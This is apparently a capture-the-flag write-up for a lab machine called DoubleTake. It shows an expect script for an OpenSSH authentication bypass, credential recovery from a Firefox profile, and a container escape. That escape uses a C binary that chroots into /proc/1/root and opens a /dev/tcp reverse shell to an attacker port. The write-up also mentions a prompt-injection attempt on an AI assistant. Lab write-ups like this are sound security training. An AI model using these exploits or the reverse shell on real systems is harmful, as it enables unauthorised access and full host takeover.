# Synopsis

**DoubleTake** is an Easy difficulty Linux machine that combines an OpenSSH authentication bypass with a Docker container escape via supply-chain attack. Initial access exploits **[CVE-2026-123158](https://github.com/Dylans7j/CVE-2026-123158-OpenSSH-Auth-Bypass)**, a vulnerability in OpenSSH on `musl`-based systems (such as Alpine Linux) where processing passwords longer than 256 bytes on a second authentication attempt within the same SSH connection causes a complete bypass. Once inside the container, a Firefox profile exposes stored credentials in `logins.json` without additional encryption (only Base64-encoded), reused as system credentials for user `bob`, granting SSH access and the user flag. Privilege escalation abuses **Zentara**, an AI-based developer assistant application that exposes a file deployment mechanism (`/deploy`) processed through Docker. Analyzing the AI conversation history reveals that the extraction pipeline invokes the host's `xz` binary directly for performance reasons. Exploiting **[CVE-2026-41567](https://github.com/advisories/GHSA-x86f-5xw2-fm2r)** in the Docker engine, a malicious `xz` binary (statically compiled, using `chroot()` over `/proc/1/root`) is packaged inside a `.tar` that overwrites the host's original executable during deployment extraction. When a legitimate `.tar.xz` file is subsequently uploaded, the pipeline invokes the compromised binary, achieving a complete container escape and a root shell on the real host.

## Skills Required

* Service enumeration and tracking recent CVEs
* Automating SSH interactions with `expect`
* Understanding Docker container architectures and supply-chain attacks

## Skills Learned

* Exploiting authentication bypass in OpenSSH on `musl` via long passwords across multiple attempts ([CVE-2026-123158](https://github.com/Dylans7j/CVE-2026-123158-OpenSSH-Auth-Bypass))
* Automating interactive SSH prompts with `expect` to exploit double-attempt conditions
* Extracting plaintext credentials from Firefox profiles (`logins.json`)
* Analyzing AI conversation history to discover implementation details of internal pipelines
* Docker container escape via host binary substitution through malicious tar extraction ([CVE-2026-41567](https://github.com/advisories/GHSA-x86f-5xw2-fm2r))
* Classic container escape technique using `chroot()` over `/proc/1/root`

## Enumeration

I started as usual, running an `Nmap` scan to identify open ports, available services, and their versions. This first reconnaissance phase helps map the machine's attack surface and determine which services needed deeper analysis.

```shell
sudo nmap -p- --open --min-rate 5000 -sS -Pn -sCV -n --disable-arp-ping --source-port 53 -oA target $ip
```

![Enumeration With Nmap](writeups/htb/src/doubletake/DoubleTake_enumeration_with_nmap.png)

The scan returned two interesting ports:

| Port    | Service | Version               | Notes                                              |
| ------- | ------- | --------------------- | --------------------------------------------------- |
| 22/tcp  | SSH     | OpenSSH 10.6          | Remote access service.                              |
| 80/tcp  | HTTP    | nginx 1.24.0 (Ubuntu) | Web server protected by HTTP Basic authentication.  |

The initial attack surface is limited to SSH and HTTP. The next step is to investigate these services looking for possible entry points.

- **SSH (22):** OpenSSH 10.6. A possible remote access vector worth investigating.
- **HTTP (80):** nginx returns `401 Unauthorized`, indicating access to the resource is protected via HTTP Basic Authentication.
- **Realm (`Zentara`):** name identifying the area protected by HTTP Basic Authentication.

## Foothold

While investigating, I remembered a vulnerability related to SSH had been published recently. So I decided to look for flaws associated with its version and found **[CVE-2026-123158](https://github.com/Dylans7j/CVE-2026-123158-OpenSSH-Auth-Bypass)**. I reviewed several PoC repositories, but one caught my attention in particular because it had the same name as the machine. What a coincidence! This vulnerability affects OpenSSH on systems using `musl`, such as Alpine Linux. The issue lies in the processing of passwords longer than 256 bytes, which can trigger an authentication bypass under specific conditions.

![Bypass Ssh Poc](writeups/htb/src/doubletake/DoubleTake_bypass_ssh_poc.png)

Since I already knew the vulnerability, I decided to test it manually, without success. I analyzed the script and compared several PoC implementations. First I used `sshpass` with a 300-character `A` password, but kept getting `Permission denied` and the connection was closed. Examining the code, I found the exploit needed two authentication attempts within the same SSH connection, so I used `expect`, which allows automating interactive responses and keeping the connection alive across both attempts. Worth noting that I tested it with the same user as in the PoC and it worked.

```bash
expect -c "
spawn ssh -o StrictHostKeyChecking=no alpine@$IP
expect \"password:\"
send \"x\r\"
expect \"password:\"
send \"$(printf 'A%.0s' {1..300})\r\"
interact
"
```

![Exploit Sshole](writeups/htb/src/doubletake/DoubleTake_exploit_SSHole.png)

| Instruction | Function                                                   |
| ----------- | ------------------------------------------------------------ |
| `spawn`     | Runs a program, for example SSH.                             |
| `expect`    | Waits for a specific response or pattern from the program.   |
| `send`      | Sends text or commands to the program.                       |
| `interact`  | Returns control of the session to the user.                  |

## Lateral Movement

Once inside the container, I started enumerating the available users and directories; there's a user called *bob*, different from the one I already had. During the search I also found a Firefox profile. Since browsers usually store credentials, I used `tree` to quickly review its content and locate files of interest. Among them I found `logins.json`.

![User Enumeration](writeups/htb/src/doubletake/DoubleTake_user_enumeration.png)

```bash
cat ~/.mozilla/firefox/zentara.default/logins.json
```

![Zentara Credentials](writeups/htb/src/doubletake/DoubleTake_zentara_credentials.png)

To my surprise, the file contained `"encType": 0`, which means the stored credentials use a format with no additional encryption and are Base64-encoded. Decoding the Base64 values, I obtained the following credentials:

| Username | Password                  |
| -------- | ------------------------- |
| bob      | CorrectHorseBatteryStaple |

### User Flag

The recovered credentials belonged to the Zentara application, identified during the Nmap scan. When I checked `/etc/passwd`, I found that `bob` also existed as a system user. I decided to try those same credentials via SSH from Kali. It worked! I gained access as `bob` and obtained the first flag by running `cat user.txt`.

![User Flag](writeups/htb/src/doubletake/DoubleTake_user_flag.png)

## Privilege Escalation

With `bob`'s credentials, I accessed the web panel on port 80. I found **Zentara**, an AI-based developer assistant application. I tried to get `/root/root.txt` via Prompt Injection, without success.

![Zentara App](writeups/htb/src/doubletake/DoubleTake_zentara_app.png)

Looking at the conversation history, I started reviewing them. In the **"Background task queue for deploys"** chat I found an important clue:

> "For xz it **shells out to the xz binary on the host** since Python's lzma module is significantly slower for large archives."

This opened a new line of investigation: check how `xz` was being executed, what permissions the process had, and whether it was possible to manipulate the binary used to achieve code execution with elevated privileges.

![Interesting Chat](writeups/htb/src/doubletake/DoubleTake_interesting_chat.png)

### Container Escape

Knowing the application ran inside Docker, I started investigating possible daemon vulnerabilities. I found several, but **[CVE-2026-41567](https://github.com/advisories/GHSA-x86f-5xw2-fm2r)** caught my attention for its possible connection to the file deployment mechanism. Reviewing Zentara's features, I noticed the **Deploy** option allowed uploading files and extracting them through the Docker engine.

![Docker Cve](writeups/htb/src/doubletake/DoubleTake_docker_cve.png)

The idea was to leverage this mechanism to introduce a malicious binary called `xz`, package it inside a `.tar` preserving the path `usr/bin/xz`, and get it to overwrite the original binary on the host. Then, when processing a `.tar.xz` file, the tampered binary would be invoked and run the code I had prepared. I recommend reading the documentation and the other chats that help understand the application better.

![Zentara Doc](writeups/htb/src/doubletake/DoubleTake_zentara_doc.png)
![Zentara Doc2](writeups/htb/src/doubletake/DoubleTake_zentara_doc2.png)

### Creating the C exploit

I prepared a C binary that attempts to escape the container by accessing the host's filesystem through `/proc/1/root`. The code mounts `proc`, uses `chroot()` to change the process's root directory, and runs a reverse shell back to my Kali machine. This procedure depends on PID 1 corresponding to the host and on having the necessary permissions — in short, it's a blind bet.

```c
#include <unistd.h>
#include <sys/mount.h>

int main() {
    mount("proc", "/proc", "proc", 0, 0);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c", "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1", 0);
    return 0;
}
```

I then compiled the code statically to avoid depending on the system's shared libraries. Finally, I prepared the directory structure `usr/bin/xz` and packaged the binary into a `.tar` file, preserving the path that would let it replace the original executable during extraction.

```bash
gcc -static -o xz xz.c
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
cd pkg && tar cf ../payload.tar usr/bin/xz && cd ..
```

![Exploit Created](writeups/htb/src/doubletake/DoubleTake_exploit_created.png)

### Uploading the exploit

First, I put `penelope` listening on port `4444` to receive the reverse shell. Then I accessed the `/deploy` endpoint from the web application and uploaded `payload.tar`, specifying `/` as the destination directory. The goal was to overwrite the host's original `xz` binary and check whether the vulnerability would allow running the exploit.

![Exploit Uploaded To Deploy](writeups/htb/src/doubletake/DoubleTake_exploit_uploaded_to_deploy.png)

### Triggering the exploit

Since no error appeared, I deduced the binary had been replaced. I prepared a test `.tar.xz` file and used `curl` to upload it to the `/deploy` endpoint, this time specifying `/workspace` as the destination directory. When processing it, the application should invoke the tampered `xz` binary and run the code I had prepared.

```bash
echo "test" > test.txt
tar -cf test.tar test.txt
xz test.tar

curl -sS -u bob:CorrectHorseBatteryStaple -F "archive=@test.tar.xz" -F "workspace=/workspace" http://10.129.1.130/deploy
```

![Docker Exploit Reverse Shell](writeups/htb/src/doubletake/DoubleTake_docker_exploit_reverse_shell.png)

The server responded with `500 Internal Server Error`, but I received an incoming connection on `penelope`. I got a shell as `root` on the real host (`root@doubletake`), completing the container escape!

### Root flag

With `root` access on the host, all that was left was to read the final flag at `/root/root.txt`, completing the DoubleTake machine.

![Root Flag](writeups/htb/src/doubletake/DoubleTake_root_flag.png)